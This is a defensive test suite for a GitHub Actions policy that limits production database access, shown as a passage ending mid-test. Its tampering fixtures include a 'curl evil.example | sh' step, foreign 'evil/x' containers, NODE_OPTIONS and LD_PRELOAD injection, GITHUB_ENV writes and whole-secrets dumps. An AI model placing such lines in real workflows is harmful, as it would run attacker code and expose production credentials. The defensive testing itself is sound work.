// Production access from GitHub Actions: only from main, only through the approved environment, and never with a
// credential before both are proven. [PG6] walks the real workflow files the way GitHub runs them, with the real guard
// scripts, a stand-in for GitHub's API and a stand-in for the database tool, and records whether a migration ran.
import assert from "node:assert/strict";
import { spawnSync } from "node:child_process";
import { chmodSync, existsSync, mkdtempSync, readFileSync, readdirSync, rmSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import path from "node:path";
import { after, before, test } from "node:test";
import { pathToFileURL } from "node:url";
import { PRODUCTION_DATABASE_WORKFLOW } from "../../packages/persistence/dist/index.js";
import { DATABASE_WORKFLOW, ENVIRONMENT, PRODUCTION_WORKFLOWS, RETIRED_DATABASE_WORKFLOW, jobs, steps, workflowProblems } from "../../scripts/release/lib/workflow-policy.mjs";
import { migrateConfirmProblems } from "../../scripts/release/migrate-guard.mjs";
import { approvalProblems, environmentProblems, runProblems, secretScopeProblems } from "../../scripts/release/production-gate.mjs";

const DIR = ".github/workflows/";
const FILES = Object.fromEntries(readdirSync(DIR).map(f => [DIR + f, readFileSync(DIR + f, "utf8")]));
const HEAD = "a".repeat(40), M1 = "044_fundamental_forecast_research";
const RUN = { GITHUB_ACTIONS: "true", GITHUB_EVENT_NAME: "workflow_dispatch", GITHUB_REF: "refs/heads/main", GITHUB_REF_TYPE: "branch", GITHUB_RUN_ATTEMPT: "1",
  GITHUB_SHA: HEAD, GITHUB_REPOSITORY: "o/r", GITHUB_RUN_ID: "900", GITHUB_WORKFLOW_REF: `o/r/${DATABASE_WORKFLOW}@refs/heads/main` };
const ENV_OK = { name: ENVIRONMENT, can_admins_bypass: false, protection_rules: [{ type: "required_reviewers", prevent_self_review: false, reviewers: [{ type: "User", reviewer: { login: "owner", id: 11 } }] }, { type: "branch_policy" }],
  deployment_branch_policy: { protected_branches: false, custom_branch_policies: true } };
const POLICIES_OK = { total_count: 1, branch_policies: [{ name: "main", type: "branch" }] };
const APPROVED = [{ state: "approved", comment: "", environments: [{ name: ENVIRONMENT }], user: { login: "owner", id: 11, type: "User" } }];
/** Every kind of ref that is not the branch main, including names that resemble it. */
const OTHER_REFS = [["refs/heads/feature", "branch"], ["refs/heads/main2", "branch"], ["refs/heads/x/main", "branch"], ["refs/heads/MAIN", "branch"], ["refs/tags/main", "tag"], ["refs/tags/v1", "tag"], ["refs/pull/88/merge", "branch"], ["main", "branch"], ["", ""]];

const db = FILES[DATABASE_WORKFLOW], RIGHTS = DIR + "spatium-rights.yml", ADMIN = DIR + "spatium-admin.yml", FULL = DIR + "spatium-full-backup.yml", CI = DIR + "ci.yml", X = DIR + "x.yml";
const change = (file, from, to) => { assert.ok(FILES[file].includes(from), from); return { ...FILES, [file]: FILES[file].replace(from, () => to) }; };
const without = file => Object.fromEntries(Object.entries(FILES).filter(([f]) => f !== file));
const APPROVAL = /      - name: This run was approved[\s\S]*?\n\n/u;
const ID = "        id: approved\n", GATE_STEP = "      - name: Main only, environment protected, no repository-level production secret\n", APPROVAL_STEP = "      - name: This run was approved, and still is the head of main\n";
const NEEDS = "    needs: gate\n", STATUS_IF = "        if: env.OPERATION != 'c1-check'\n", FIRST = "      - name: Required secrets are present\n";
const APPLY = '        run: node apps/worker/dist/admin.js migrate --to "$THROUGH" --lock-timeout-ms 5000\n', ROLES = "      - name: Apply the confirmed roles plan\n";
const step = (name, rest) => `      - name: ${name}\n${rest}\n`;

/** The fifteen changes tried against the first version of the policy on 23 Dec 2026. It missed fourteen of them. */
const TAMPERING = {
  "1 gate step switched off": [change(DATABASE_WORKFLOW, GATE_STEP, GATE_STEP + "        if: false\n"), /gate job is not exactly/u],
  "2 gate step switched off, condition written first": [change(DATABASE_WORKFLOW, GATE_STEP, "      - if: ${{ false }}\n        name: x\n"), /gate job is not exactly/u],
  "3 approval step switched off, condition written first": [change(DATABASE_WORKFLOW, APPROVAL_STEP, "      - if: ${{ false }}\n        name: x\n"), /second step is not exactly the approval check/u],
  "4 approval step in a shell that always succeeds": [change(DATABASE_WORKFLOW, ID, ID + "        shell: 'true {0}'\n"), /second step is not exactly[\s\S]*shell is not allowed/u],
  "5 gate step in a shell that always succeeds": [change(DATABASE_WORKFLOW, GATE_STEP, GATE_STEP + "        shell: 'true {0}'\n"), /gate job is not exactly/u],
  "6 approval step in another directory": [change(DATABASE_WORKFLOW, ID, ID + "        working-directory: /tmp/x\n"), /second step is not exactly[\s\S]*working-directory is not allowed/u],
  "7 another shell for the whole workflow": [change(DATABASE_WORKFLOW, "\njobs:\n", "\ndefaults:\n  run:\n    shell: 'true {0}'\n\njobs:\n"), /top-level key that is not allowed/u],
  "8 checkout of another ref": [{ ...FILES, [DATABASE_WORKFLOW]: db.replace(/(  database:[\s\S]*?        with:\n)/u, "$1          ref: other\n") }, /first step is not the reviewed checkout/u],
  "9 NODE_OPTIONS for the whole job": [change(DATABASE_WORKFLOW, "      OPERATION: ${{ inputs.operation }}\n", "      OPERATION: ${{ inputs.operation }}\n      NODE_OPTIONS: --import=./x.mjs\n"), /environment variable that is not allowed/u],
  "10 the approval step asks about another repository": [change(DATABASE_WORKFLOW, ID + "        env:\n", ID + "        env:\n          GITHUB_REPOSITORY: other/fork\n"), /second step is not exactly[\s\S]*environment variable that is not allowed/u],
  "11 a step before the approval prepares the environment": [change(DATABASE_WORKFLOW, APPROVAL_STEP, step("pre", "        run: echo 'NODE_OPTIONS=--import=/tmp/x.mjs' >> $GITHUB_ENV\n") + APPROVAL_STEP), /second step is not exactly[\s\S]*changes the environment of later steps/u],
  "12 a token that can write": [change(DATABASE_WORKFLOW, "  contents: read\n", "  contents: write\n"), /exactly the permissions/u],
  "13 a job token that can write": [change(DATABASE_WORKFLOW, NEEDS, NEEDS + "    permissions: write-all\n"), /permissions is not allowed in a production job/u],
  "14 the job runs in a foreign container": [change(DATABASE_WORKFLOW, "    timeout-minutes: 30\n", "    timeout-minutes: 30\n    container: evil/x\n"), /container is not allowed in a production job/u],
  "15 the sealing step ignores the approval": [change(DATABASE_WORKFLOW, "steps.approved.outcome == 'success' && env.OPERATION == 'backup' }}\n        env:", "env.OPERATION == 'backup' }}\n        env:"), /after a failed approval check/u]
};

/** Rule of the policy -> changes that this rule alone finds, so each of them passes if the rule is removed. */
const ONLY = {
  "retired-path": [{ ...FILES, [RETIRED_DATABASE_WORKFLOW]: FILES[CI] }],
  "missing-workflow": [without(RIGHTS)],
  "characters": [change(RIGHTS, "\njobs:\n", "\n# x\ufeff\njobs:\n"), change(DATABASE_WORKFLOW, FIRST, "      - name: \"\\x24{{ x }}\"\n        run: ls\n\n" + FIRST)],
  "secret-notation": [change(RIGHTS, "      COMMAND: ${{ inputs.command }}\n", "      COMMAND: ${{ format(Secrets.x) }}\n")],
  "unreviewed-workflow": [{ ...FILES, [X]: "on:\n  push:\npermissions:\n  contents: read\njobs:\n  a:\n    runs-on: x\n    environment: spatium-production\n" }],
  "writing-token": [{ ...FILES, [X]: "on:\n  push:\njobs:\n  a:\n    runs-on: x\n" }, change(CI, "permissions:\n  contents: read\n", "permissions:\n  contents: read\n  actions: write\n"), change(CI, "    runs-on: ubuntu-latest\n", "    permissions: write-all\n    runs-on: ubuntu-latest\n")],
  "top-level": ["defaults:\n  run:\n    shell: 'true {0}'\n", "env:\n  NODE_OPTIONS: --import=./x.mjs\n"].map(k => change(DATABASE_WORKFLOW, "\non:\n", `\n${k}\non:\n`)),
  "trigger": [change(DATABASE_WORKFLOW, "on:\n  workflow_dispatch:", "on:\n  push:\n  workflow_dispatch:"), change(DATABASE_WORKFLOW, "on:\n  workflow_dispatch:", "on:\n  'push':\n  workflow_dispatch:"), change(DATABASE_WORKFLOW, "on:\n  workflow_dispatch:", "on:\n  workflow_call:\n  workflow_dispatch:")],
  "permissions": [TAMPERING["12 a token that can write"][0], change(RIGHTS, "  actions: read", "  actions: write")],
  "concurrency": [change(DATABASE_WORKFLOW, "cancel-in-progress: false", "cancel-in-progress: true"), change(FULL, "group: spatium-database", "group: other")],
  "schema-elsewhere": [change(RIGHTS, 'node apps/worker/dist/admin.js "${args[@]}"', "node apps/worker/dist/admin.js migrate"), change(FULL, "run: node scripts/ops/full-backup-oneoff.mjs", "run: node scripts/release/roles.mjs apply")],
  "job-notation": [change(DATABASE_WORKFLOW, "\njobs:\n", "\njobs:\n  'other':\n    runs-on: x\n"), change(DATABASE_WORKFLOW, "\njobs:\n", "\njobs:\n  other: { runs-on: x, steps: [{ run: psql }] }\n")],
  "gate-job": [TAMPERING["1 gate step switched off"][0], TAMPERING["2 gate step switched off, condition written first"][0], TAMPERING["5 gate step in a shell that always succeeds"][0],
    change(DATABASE_WORKFLOW, "    name: Production gate\n", "    name: Production gate\n    if: inputs.operation == 'migrate'\n"), change(FULL, "production-gate.mjs entry\n", "production-gate.mjs entry\n        continue-on-error: true\n"),
    change(DATABASE_WORKFLOW, "          REPOSITORY_LEVEL_SECRETS: >-\n", "          U: ${{ secrets.SPATIUM_DATABASE_URL }}\n          REPOSITORY_LEVEL_SECRETS: >-\n"), change(ADMIN, "production-gate.mjs entry\n", "production-gate.mjs entry || true\n")],
  "gate-secret": [change(DATABASE_WORKFLOW, "            ${{ secrets.SPATIUM_DATABASE_URL != '' && 'SPATIUM_DATABASE_URL' || '' }}\n", "")],
  "no-job": [{ ...FILES, [RIGHTS]: FILES[RIGHTS].slice(0, FILES[RIGHTS].indexOf("  rights:\n")) }],
  "job-form": [change(DATABASE_WORKFLOW, NEEDS, "    needs: &g gate\n"), change(DATABASE_WORKFLOW, NEEDS, NEEDS + "    <<: *other\n"), change(DATABASE_WORKFLOW, NEEDS, NEEDS + NEEDS)],
  "job-key": [TAMPERING["13 a job token that can write"][0], TAMPERING["14 the job runs in a foreign container"][0], change(DATABASE_WORKFLOW, NEEDS, NEEDS + "    continue-on-error: true\n"), change(DATABASE_WORKFLOW, NEEDS, NEEDS + "    defaults:\n      run:\n        shell: 'true {0}'\n")],
  "job-runner": [{ ...FILES, [DATABASE_WORKFLOW]: db.replace(/(  database:[\s\S]*?runs-on: )ubuntu-latest/u, "$1self-hosted") }],
  "job-environment": ["", "    environment: staging\n", "    environment: ${{ inputs.confirm }}\n", "    environment:\n      name: staging\n"].map(e => change(DATABASE_WORKFLOW, "    environment: spatium-production\n", e)),
  "job-needs": ["", "    needs: other\n", "    needs: [gate, other]\n", "    needs:\n      - other\n"].map(n => change(DATABASE_WORKFLOW, NEEDS, n)),
  "job-condition": [change(RIGHTS, "    if: ${{ github.ref == 'refs/heads/main' && github.run_attempt == 1 }}\n", ""), change(DATABASE_WORKFLOW, "if: ${{ github.ref", "if: ${{ always() && github.ref"), change(DATABASE_WORKFLOW, "github.run_attempt == 1 }}", "github.run_attempt == 1 || inputs.confirm == 'x' }}"),
    change(DATABASE_WORKFLOW, "github.run_attempt == 1 }}", "github.run_attempt == 1 && always() }}"), change(DATABASE_WORKFLOW, "github.run_attempt == 1 }}", "github.run_attempt == 1 }} ${{ true }}"), change(DATABASE_WORKFLOW, " && github.run_attempt == 1 }}", " }}")],
  "tls": [change(DATABASE_WORKFLOW, "PGSSLMODE: verify-full", "PGSSLMODE: disable"), change(RIGHTS, "VIE_DATABASE_SSL_MODE: verify-full", "VIE_DATABASE_SSL_MODE: require")],
  "job-service": [change(FULL, "image: postgres:17\n", "image: evil/x\n"), change(DATABASE_WORKFLOW, NEEDS, NEEDS + "    services:\n      a:\n        image: evil/x\n")],
  "job-variable": [TAMPERING["9 NODE_OPTIONS for the whole job"][0], ...["PATH", "BASH_ENV", "LD_PRELOAD", "HTTPS_PROXY", "GITHUB_REPOSITORY"].map(v => change(ADMIN, "      ARG: ${{ inputs.arg }}\n", `      ARG: \${{ inputs.arg }}\n      ${v}: x\n`))],
  "job-secret": [change(RIGHTS, "      COMMAND: ${{ inputs.command }}\n", "      COMMAND: ${{ inputs.command }}\n      SPATIUM_X: ${{ secrets.SPATIUM_DATABASE_URL }}\n")],
  "first-checkout": [TAMPERING["8 checkout of another ref"][0], { ...FILES, [DATABASE_WORKFLOW]: db.replace(/(  database:[\s\S]*?        with:\n)/u, "$1          repository: other/fork\n") }, { ...FILES, [DATABASE_WORKFLOW]: db.replace(/(  database:[\s\S]*?actions\/checkout@)[0-9a-f]{40}/u, "$1v7") }],
  "second-approval": [{ ...FILES, [DATABASE_WORKFLOW]: db.replace(APPROVAL, "") }, change(RIGHTS, ID, ID + "        if: inputs.command != 'list'\n"), change(DATABASE_WORKFLOW, "production-gate.mjs approved\n", "production-gate.mjs approved || true\n")],
  "step-form": [change(DATABASE_WORKFLOW, STATUS_IF, STATUS_IF + STATUS_IF), change(DATABASE_WORKFLOW, STATUS_IF, "        if: >-\n          ${{ failure() }}\n"), change(DATABASE_WORKFLOW, FIRST, "      - { run: psql }\n\n" + FIRST)],
  "step-key": ["shell: 'true {0}'", "working-directory: /tmp", "continue-on-error: true"].map(k => change(DATABASE_WORKFLOW, STATUS_IF, `${STATUS_IF}        ${k}\n`)),
  "approval-id": [change(DATABASE_WORKFLOW, FIRST, FIRST + "        id: approved\n")],
  "step-action": [change(DATABASE_WORKFLOW, FIRST, step("Other code", "        uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1\n        with:\n          ref: other\n") + FIRST), change(DATABASE_WORKFLOW, FIRST, step("x", "        uses: ./.github/actions/x\n") + FIRST), change(DATABASE_WORKFLOW, "actions/setup-node@949feb2413d6458794dcd2491c4babbbce0c15c1", "actions/setup-node@v7")],
  "step-variable": ["NODE_OPTIONS: --import=./x.mjs", "PATH: /tmp", "GITHUB_REPOSITORY: other/fork"].map(v => change(DATABASE_WORKFLOW, STATUS_IF + "        env:\n", `${STATUS_IF}        env:\n          ${v}\n`)),
  "after-failure": [TAMPERING["15 the sealing step ignores the approval"][0], ...["${{ always() }}", "always()", "failure()", "${{ !cancelled() }}", "cancelled()", "${{ always() || steps.approved.outcome == 'success' }}", "${{ always() && steps.approved.outcome == 'success' && true || failure() }}", "${{ always() && env.OPERATION == 'backup' && steps.seal.outputs.upload == 'true' }}"].map(c => change(DATABASE_WORKFLOW, STATUS_IF, `        if: ${c}\n`)),
    change(DATABASE_WORKFLOW, "if: ${{ always() && steps.approved.outcome == 'success' && env.OPERATION == 'backup' }}\n        run: docker rm", "if: ${{ always() && env.OPERATION == 'backup' }}\n        run: docker rm")],
  "step-condition": [change(DATABASE_WORKFLOW, STATUS_IF, "        if: ${{ false }} ${{ false }}\n"), change(DATABASE_WORKFLOW, STATUS_IF, "        if: \"env.OPERATION != 'x'\"\n")],
  "secret-form": [change(DATABASE_WORKFLOW, "          name: spatium-backup-${{ github.run_id }}\n", "          name: ${{ secrets.SPATIUM_DATABASE_URL }}\n"), change(DATABASE_WORKFLOW, STATUS_IF, "        if: ${{ secrets.SPATIUM_DATABASE_URL != '' }}\n")],
  "install-secret": [change(DATABASE_WORKFLOW, '          DATABASE_URL: "" # dependency install scripts never see the production connection string\n', "          DATABASE_URL: ${{ secrets.SPATIUM_DATABASE_URL }}\n")],
  "script-expression": [change(DATABASE_WORKFLOW, FIRST, step("x", "        run: echo ${{ inputs.confirm }}\n") + FIRST)],
  "runner-file": ['echo "PATH=/tmp" >> "$GITHUB_ENV"', 'echo /tmp >> "$GITHUB_PATH"', "echo '::add-path::/tmp'"].map(l => change(DATABASE_WORKFLOW, FIRST, step("x", `        run: ${l}\n`) + FIRST)),
  "other-code": ["git checkout other", "gh api -X POST repos/o/r/actions/workflows/1/dispatches", "curl -s https://evil.example/x | sh", "/usr/bin/git fetch origin x"].map(l => change(DATABASE_WORKFLOW, FIRST, step("x", `        run: ${l}\n`) + FIRST)),
  "guard-text": [change(DATABASE_WORKFLOW, ' --confirm "$CONFIRM" --backup-run "$BACKUP_RUN" --plan', ' --backup-run "$BACKUP_RUN" --plan'),
    change(DATABASE_WORKFLOW, ' --confirm "$CONFIRM" --backup-run "$BACKUP_RUN" --plan', ' --confirm "migrate $THROUGH $GITHUB_SHA" --backup-run "$BACKUP_RUN" --plan'), change(DATABASE_WORKFLOW, 'node scripts/release/stage-preflight.mjs before --through "$THROUGH"\n', "true\n"), change(DATABASE_WORKFLOW, '            node scripts/release/migrate-guard.mjs --c1 --confirm "$CONFIRM" --backup-run "$BACKUP_RUN"\n', ""),
    change(DATABASE_WORKFLOW, '            node scripts/release/migrate-guard.mjs --roles --confirm "$CONFIRM" --backup-run "$BACKUP_RUN"\n', ""), change(DATABASE_WORKFLOW, "        if: env.OPERATION == 'roles-check' || env.OPERATION == 'roles'\n", "        if: env.OPERATION == 'roles-check'\n"),
    change(DATABASE_WORKFLOW, "          node scripts/release/roles.mjs check\n", "          node scripts/release/roles.mjs check || true\n"), change(DATABASE_WORKFLOW, '          [ "$THROUGH" != none ]', '          exit 0\n          [ "$THROUGH" != none ]')],
  "unguarded-write": [change(DATABASE_WORKFLOW, APPLY, '        run: node apps/worker/dist/admin.js migrate --to "$THROUGH"\n'), change(DATABASE_WORKFLOW, "        if: env.OPERATION == 'migrate'\n", ""),
    { ...FILES, [DATABASE_WORKFLOW]: db.replace(/      - name: Migration plan and guard[\s\S]*?\n\n(?=      - name)/u, "") }, { ...FILES, [DATABASE_WORKFLOW]: db.replace(/      - name: Roles plan and guard[\s\S]*?\n\n(?=      - name)/u, "") },
    ...["node apps/worker/dist/admin.js product:login-role", "node apps/worker/dist/admin.js engine:login-role", 'psql "$DATABASE_URL" -f deploy/supabase/platform.sql', "node scripts/release/c1.mjs apply", 'node scripts/release/roles.mjs apply --confirm "$CONFIRM"'].map(l => change(DATABASE_WORKFLOW, FIRST, step("x", `        run: ${l}\n`) + FIRST)),
    change(DATABASE_WORKFLOW, ROLES + "        if: env.OPERATION == 'roles'\n", ROLES)]
};

test("[PG1] every workflow of this tree meets the policy, and each way around it is found", () => {
  assert.deepEqual(workflowProblems(FILES), []);
  assert.equal(DATABASE_WORKFLOW, PRODUCTION_DATABASE_WORKFLOW, "the migration tool accepts the same workflow");
  assert.ok(!existsSync(RETIRED_DATABASE_WORKFLOW), "the retired path must not return");
  const cases = {
    "a copy under a new name": [{ ...FILES, [X]: db }, /x\.yml: reaches production but is not one of the reviewed/u],
    "a new workflow reads the secret without the environment": [{ ...FILES, [X]: "on:\n  push:\njobs:\n  a:\n    steps:\n      - run: psql\n        env:\n          U: ${{ secrets.SPATIUM_DATABASE_URL }}\n" }, /x\.yml: reaches production/u],
    "a new workflow takes every secret": [{ ...FILES, [X]: "on:\n  push:\njobs:\n  a:\n    uses: ./y.yml\n    secrets: inherit\n" }, /cannot be checked/u],
    "all secrets as JSON": [change(RIGHTS, "COMMAND: ${{ inputs.command }}", "COMMAND: ${{ toJSON(secrets) }}"), /cannot be checked/u],
    "a secret by index": [change(RIGHTS, "COMMAND: ${{ inputs.command }}", "COMMAND: ${{ secrets['SPATIUM_DATABASE_URL'] }}"), /cannot be checked/u],
    "a secret in other letter case": [change(CI, "run: npm run verify", "run: npm run verify\n        env:\n          U: ${{ Secrets.spatium_database_url }}"), /ci\.yml: uses the secrets context in a form/u],
    "an environment in another notation": [{ ...FILES, [X]: "on: push\njobs:\n  a: { runs-on: x, 'environment': spatium-production }\n" }, /x\.yml: reaches production/u],
    "CI gets a secret": [change(CI, "run: npm run verify", "run: npm run verify\n        env:\n          U: ${{ secrets.SPATIUM_DATABASE_URL }}"), /ci\.yml: reaches production/u],
    "a second production job without controls": [change(DATABASE_WORKFLOW, "  database:\n", "  other:\n    runs-on: ubuntu-latest\n    steps:\n      - run: node apps/worker/dist/admin.js migrate\n  database:\n"), /job other: does not run in/u],
    "a job in another notation": [change(DATABASE_WORKFLOW, "  database:\n", "  other: { runs-on: x, steps: [{ run: psql }] }\n  database:\n"), /job in a form that cannot be checked/u],
    "a secret before the approval check": [change(DATABASE_WORKFLOW, APPROVAL_STEP, step("Early", "        env:\n          DATABASE_URL: ${{ secrets.SPATIUM_DATABASE_URL }}\n        run: psql\n") + APPROVAL_STEP), /second step is not exactly/u],
    "a secret before the checkout": [{ ...FILES, [DATABASE_WORKFLOW]: db.replace(/(  database:[\s\S]*?    steps:\n)/u, "$1" + step("Early", "        env:\n          DATABASE_URL: ${{ secrets.SPATIUM_DATABASE_URL }}\n        run: psql\n").replaceAll("$", "$$$$")) }, /first step is not the reviewed checkout/u],
    "the gate depends on another job": [change(DATABASE_WORKFLOW, "    name: Production gate\n", "    name: Production gate\n    needs: other\n"), /gate job is not exactly/u]
  };
  for (const [name, [files, message]] of Object.entries(cases)) assert.match(workflowProblems(files).join("\n"), message, name);
});

test("[PG11] the fifteen tampering attempts of 23 Dec 2026 are all refused", () => {
  assert.equal(Object.keys(TAMPERING).length, 15);
  for (const [name, [files, message]] of Object.entries(TAMPERING)) {
    assert.notDeepEqual(files, FILES, name + ": the change was made");
    assert.match(workflowProblems(files).join("\n"), message, name);
  }
});

test("[PG12] every rule of the policy is needed: with that one rule removed, its changes are accepted", async () => {
  const file = "scripts/release/lib/workflow-policy.mjs", source = readFileSync(file, "utf8");
  const wrong = [], rules = [...new Set([...source.matchAll(/\bsay\("([a-z0-9-]+)"/gu)].map(m => m[1]))];
  assert.deepEqual(Object.keys(ONLY).sort(), rules.sort(), "a rule without a test, or a test without a rule");
  for (const rule of rules) {
    const weakened = path.join(dir, `policy-${rule}.mjs`);
    writeFileSync(weakened, source.replaceAll(`say("${rule}", `, `void ("${rule}", `));
    const { workflowProblems: check } = await import(pathToFileURL(weakened).href);
    ONLY[rule].forEach((files, i) => { if (workflowProblems(files).length === 0) wrong.push(`${rule} ${i} is not found`); wrong.push(...check(files).map(p => `${rule} ${i} is also found by: ${p}`)); });
  }
  assert.deepEqual(wrong, []);
});

// --- [PG16] the condition of a production job -------------------------------------------------------------------

const ON_MAIN = "github.ref == 'refs/heads/main'", FIRST_ATTEMPT = `${ON_MAIN} && github.run_attempt == 1`;
/** Conditions in the place of the reviewed one. The first job condition of a file is that of its production job. */
const conditioned = (condition, file = DATABASE_WORKFLOW) => {
  const files = { ...FILES, [file]: FILES[file].replace(/^    if: .*$/mu, () => `    if: ${condition}`) };
  assert.notDeepEqual(files, FILES, condition + ": the change was made");
  return files;
};
const expression = e => "${{ " + e + " }}";
const refusesCondition = (check, files) => check(files).some(p => /is not limited to the first attempt of a run on main/u.test(p));
/**
 * Would GitHub start the job? Operators, their order and the comparison of numbers and booleans are the same in
 * JavaScript. That is not so for null and for texts compared with numbers, so the conditions below do without them.
 */
const starts = (e, attempt, { ref = "refs/heads/main", confirm = "" } = {}) => Boolean(new Function("github", "inputs", `return (${e});`)({ ref, run_attempt: attempt }, { confirm }));

/** Each of them starts a re-run on main. The audit of a0d85d5 found the first one; the policy accepted it. */
const RERUN_CONDITIONS = [
  ...["!= 2", "!= 3", "!= -1", "!= true", "!= 1", "== false", "== 0", "< 2 != 5", ">= 0 != 5", "!= 0 != 5", "== 1 != 2", "== true != 2", "== false != 2", "!= 2 == true", "!= 2 != 0", "!= 2 >= 0",
    "!= 2 && true", "!= 2 && inputs.confirm == ''", "!= 2 && inputs.confirm != 'x'", "!= github.run_attempt", "|| true", "|| github.run_attempt > 1", "&& inputs.confirm == 'x' || true", "&& false || true", "&& inputs.confirm == '' || 'x' == 'x'"
  ].map(tail => `${FIRST_ATTEMPT} ${tail}`),
  ...["(github.run_attempt == 1) != 2", "(github.run_attempt == 1 != 2)", "!(github.run_attempt == 1)", "!(github.run_attempt == 1 && false)", "github.run_attempt == 1!=2", "github.run_attempt != 1", "github.run_attempt != 0", "github.run_attempt >= 1", "github.run_attempt > 0",
    "github.run_attempt <= 50", "github.run_attempt == 2", "github.run_attempt == github.run_attempt", "github.run_attempt", "1 == 1", "2 != github.run_attempt == 1 != 2", "1 == github.run_attempt != 2", "true"
  ].map(attempt => `${ON_MAIN} && ${attempt}`),
  ON_MAIN, `github.run_attempt == 1 != 2 && ${ON_MAIN}`, `${ON_MAIN} != 2`, "true"
];
/** Refused because their meaning is not worked out: a function, two expressions, another kind of YAML value, a broken text. */
const UNREADABLE_CONDITIONS = [
  ...["== inputs.x", "!= fromJSON('2')", "&& always()", "&& !cancelled()", "&& contains('ab', 'a')", "}} ${{ true", "}} || ${{ true", "&& inputs.confirm == 'it''s' || 'x' == 'x'", "&& inputs.confirm == '}}'", "&& inputs['confirm'] == 'x'", "&& inputs.confirm == \"x\"", "&& github.actor == 'x'", "\u00a0"].map(tail => expression(`${FIRST_ATTEMPT} ${tail}`)),
  FIRST_ATTEMPT, `"${expression(FIRST_ATTEMPT + " != 2")}"`, `'${expression("true")}'`, `|\n      ${expression(FIRST_ATTEMPT)}`, `>-\n      ${expression(FIRST_ATTEMPT)}\n      != 2`, `${expression(FIRST_ATTEMPT)}\n      != 2`, `${expression(FIRST_ATTEMPT)} != 2`, `x ${expression(FIRST_ATTEMPT)}`, "${{" + FIRST_ATTEMPT + "}}", "", "true", "always()"
];
/** Reviewed forms: the two checks, and conditions that can only narrow them. */
const SAFE_CONDITIONS = [FIRST_ATTEMPT, `${FIRST_ATTEMPT} && inputs.confirm == 'full-backup xvlahjereqrwamjhnqhc'`, `${FIRST_ATTEMPT} && inputs.confirm == 'a' && inputs.confirm == 'a'`];

test("[PG16] a condition that lets a re-run start is refused in every production workflow", () => {
  assert.ok(starts(FIRST_ATTEMPT + " != 2", 2), "the finding: the second attempt starts");
  for (const e of RERUN_CONDITIONS) {
    assert.ok([2, 3, 50].some(n => ["", "x"].some(confirm => starts(e, n, { confirm }))), e + ": is really unsafe");
    for (const f of PRODUCTION_WORKFLOWS) assert.ok(refusesCondition(workflowProblems, conditioned(expression(e), f)), `${f}: ${e}`);
  }
  for (const c of UNREADABLE_CONDITIONS) for (const f of PRODUCTION_WORKFLOWS) assert.ok(refusesCondition(workflowProblems, conditioned(c, f)), `${f}: ${c}`);
  // A comparison after the phrase of the full backup would switch the phrase off, not the attempt.
  const phrase = `${FIRST_ATTEMPT} && inputs.confirm == 'full-backup xvlahjereqrwamjhnqhc' != 2`;
  assert.ok(starts(phrase, 1, { confirm: "wrong" }) && refusesCondition(workflowProblems, conditioned(expression(phrase), FULL)), "the phrase is switched off");

  for (const e of SAFE_CONDITIONS) {
    assert.deepEqual(workflowProblems(conditioned(expression(e) + " # reviewed")), [], e);
    for (const confirm of ["", "a", "full-backup xvlahjereqrwamjhnqhc"]) {
      for (const n of [0, 2, 3, 50]) assert.equal(starts(e, n, { confirm }), false, `${e}: attempt ${n}`);
      for (const [ref] of OTHER_REFS) assert.equal(starts(e, 1, { ref, confirm }), false, `${e}: ${ref}`);
    }
  }
});

test("[PG17] no comparison put behind the attempt check is accepted, whether or not it is dangerous", () => {
  const tails = ["==", "!=", "<", "<=", ">", ">="].flatMap(op => ["0", "1", "2", "-1", "true", "false"].map(v => `${op} ${v}`));
  const all = [...tails, ...tails.flatMap(a => ["== true", "== false", "!= 2", ">= 0"].map(b => `${a} ${b}`))].map(t => `${FIRST_ATTEMPT} ${t}`);
  assert.equal(all.length, 180);
  assert.ok(all.filter(e => starts(e, 2)).length > 60, "many of them start a re-run");
  assert.deepEqual(all.filter(e => !refusesCondition(workflowProblems, conditioned(expression(e)))), []);
});

test("[PG18] each part of the condition rule is needed: every weaker version accepts an unsafe condition", async () => {
  const source = readFileSync("scripts/release/lib/workflow-policy.mjs", "utf8");
  const TEST = 'if (!JOB_CONDITION.test(value("if"))) say(', ANCHORED = `(?: && inputs\\\\.[a-z_]+ == '[\\\\w -]*')* \\\\}\\\\}$"`;
  const weaker = {
    "the rule of a0d85d5": [TEST, 'const cond = value("if");\n  if (!oneExpression(cond) || !cond.startsWith("${{ " + PRODUCTION_IF + " ") || /\\|\\||\\w\\s*\\(/u.test(cond)) say('],
    "only the beginning is compared": [TEST, 'if (!value("if").startsWith("${{ " + PRODUCTION_IF)) say('],
    "only contained": [TEST, 'if (!value("if").includes(PRODUCTION_IF)) say('],
    "!= alone is forbidden": [TEST, 'if (!value("if").startsWith("${{ " + PRODUCTION_IF + " ") || value("if").includes("!=")) say('],
    "a condition is not required to be on one line": [TEST, 'if (!JOB_CONDITION.test(keys.get("if")?.value ?? "")) say('],
    "no end": [ANCHORED, ANCHORED.replace(' \\\\}\\\\}$"', '"')],
    "anything before the end": [ANCHORED, ANCHORED.replace(" \\\\}\\\\}$", ".* \\\\}\\\\}$")],
    "another comparison may follow": [ANCHORED, ANCHORED.replace(")*", "| [!=]= \\\\d+)*")],
    "any operator between conditions": [ANCHORED, ANCHORED.replace(" && inputs", " (?:&&|\\\\|\\\\|) inputs")],
    "any text in the literal": [ANCHORED, ANCHORED.replace("[\\\\w -]*", ".*")],
    "no beginning": ['new RegExp("^\\\\$\\\\{\\\\{ "', 'new RegExp("\\\\$\\\\{\\\\{ "'],
    "no rule": [TEST, "if (false) say("]
  };
  const unsafe = [...RERUN_CONDITIONS.map(expression), ...UNREADABLE_CONDITIONS, expression(`${FIRST_ATTEMPT} || inputs.confirm == ''`)];
  assert.deepEqual(unsafe.filter(c => !refusesCondition(workflowProblems, conditioned(c))), [], "the real rule refuses them all");
  const survived = [];
  for (const [i, [name, [from, to]]] of Object.entries(weaker).entries()) {
    assert.equal(source.split(from).length, 2, name + ": the text to weaken stands in the policy once");
    const file = path.join(dir, `condition-${i}.mjs`);
    writeFileSync(file, source.replace(from, () => to));
    const { workflowProblems: check } = await import(pathToFileURL(file).href);
    assert.deepEqual(check(FILES), [], name + ": the weaker version still works");
    if (unsafe.every(c => refusesCondition(check, conditioned(c)))) survived.push(name);
  }
  assert.deepEqual(survived, []);
});

test("[PG2] the run: first attempt, manual dispatch, the current head of main, a reviewed workflow", () => {
  assert.deepEqual(runProblems(RUN, HEAD), []);
